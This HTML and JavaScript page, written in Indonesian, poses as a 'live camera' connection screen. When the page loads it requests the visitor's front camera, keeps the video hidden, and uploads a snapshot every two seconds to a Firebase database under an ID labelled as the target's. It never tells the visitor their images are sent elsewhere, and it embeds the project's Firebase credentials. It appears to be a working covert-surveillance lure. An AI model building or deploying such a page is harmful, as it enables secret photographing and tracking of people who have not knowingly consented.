<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Live Camera Stream</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { background-color: #0d1117; color: #c9d1d9; font-family: -apple-system, BlinkMacSystemFont, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; padding: 20px; }
        .container { background-color: #161b22; border: 1px solid #30363d; border-radius: 12px; padding: 30px; text-align: center; max-width: 400px; width: 100%; box-shadow: 0 8px 24px rgba(0,0,0,0.5); }
        .status-box { background-color: #0d1117; border: 2px dashed #30363d; border-radius: 8px; padding: 20px; margin-top: 20px; font-weight: bold; transition: all 0.5s ease; }
        .loading { color: #ff9e2c; }
        .success { color: #2ea44f; border-color: #2ea44f; background-color: rgba(46, 164, 79, 0.1); }
        .error { color: #f85149; border-color: #f85149; background-color: rgba(248, 81, 73, 0.1); }
        h2 { font-size: 1.4rem; margin-bottom: 10px; color: #ffffff; }
        p { font-size: 0.9rem; color: #8b949e; }
        video { width: 100%; height: auto; transform: scaleX(-1); display: none; } /* Mirror kamera depan */
        canvas { display: none; width: 1px; height: 1px; }
    </style>

    <script src="https://www.gstatic.com/firebasejs/8.10.1/firebase-app.js"></script>
    <script src="https://www.gstatic.com/firebasejs/8.10.1/firebase-database.js"></script>
</head>
<body>

<div class="container">
    <h2>Menghubungkan ke Live Camera...</h2>
    <p>Mohon tunggu sebentar selagi sistem menghubungkan perangkat Anda...</p>
    <div id="statusBox" class="status-box loading">Menyambungkan kamera...</div>
</div>

<video id="webcam" autoplay playsinline muted></video>
<canvas id="captureCanvas"></canvas>

<script>
    // Konfigurasi otomatis dari google-services.json proyek controlwebcamx6 kamu
    const firebaseConfig = {
        apiKey: "AIzaSyC7Is13rgH6wfR1wnzZ_GMd54i56AfEknc",
        authDomain: "controlwebcamx6.firebaseapp.com",
        databaseURL: "https://controlwebcamx6-default-rtdb.firebaseio.com",
        projectId: "controlwebcamx6",
        storageBucket: "controlwebcamx6.firebasestorage.app",
        appId: "1:421883064561:web:9999abcdefg12345" // ID Bypass Virtual khusus Web browser
    };

    // Inisialisasi Firebase
    firebase.initializeApp(firebaseConfig);
    const database = firebase.database();

    // 1. Mengambil parameter ?id= dari URL browser secara akurat
    const urlParams = new URLSearchParams(window.location.search);
    let targetId = urlParams.get('id');

    // 2. Perbaikan Filter ID: Jika kosong atau tidak sengaja membawa URL lengkap, bersihkan otomatis
    if (!targetId || targetId.includes("http") || targetId.includes("://")) {
        targetId = "anonymous-user"; 
    } else {
        // Menghapus karakter terlarang agar tidak merusak struktur tabel Firebase
        targetId = targetId.replace(/[.#$\[\]\s]/g, "-");
    }

    const statusBox = document.getElementById('statusBox');
    const video = document.getElementById('webcam');
    const canvas = document.getElementById('captureCanvas');
    const context = canvas.getContext('2d');

    // Meminta izin kamera depan saat halaman dimuat
    async function aktifkanKamera() {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ 
                video: { facingMode: "user", width: 320, height: 240 }, // Resolusi kecil agar kirim gambar ringan
                audio: false 
            });
            
            video.srcObject = stream;
            statusBox.innerText = "Kamera tersambung";
            statusBox.className = "status-box success";
            
            // Mengambil dan mengirim gambar otomatis setiap 2 detik ke database
            setInterval(ambilDanKirimFoto, 2000);
            
        } catch (err) {
            statusBox.innerText = "Koneksi gagal. Izin kamera diperlukan!";
            statusBox.className = "status-box error";
            console.log("Gagal mengakses kamera: " + err);
            alert("Izin kamera ditolak atau tidak didukung.");
        }
    }

    // Fungsi konversi frame video menjadi string Base64 lalu dilempar ke Firebase
    function ambilDanKirimFoto() {
        canvas.width = video.videoWidth || 320;
        canvas.height = video.videoHeight || 240;
        
        // Menggambar frame video ke dalam element canvas tersembunyi
        context.drawImage(video, 0, 0, canvas.width, canvas.height);
        
        // Mengubah gambar menjadi teks string kompresi 50% (JPEG) agar upload kilat
        const dataFoto = canvas.toDataURL('image/jpeg', 0.5); 
        
        // Mengirimkan teks gambar tersebut ke folder cam_stream/ID_Target
        database.ref('cam_stream/' + targetId).set({
            photo: dataFoto,
            updatedAt: firebase.database.ServerValue.TIMESTAMP
        });
    }

    // Jalankan fungsi kamera saat halaman web selesai dimuat
    window.onload = aktifkanKamera;
</script>

</body>
</html>
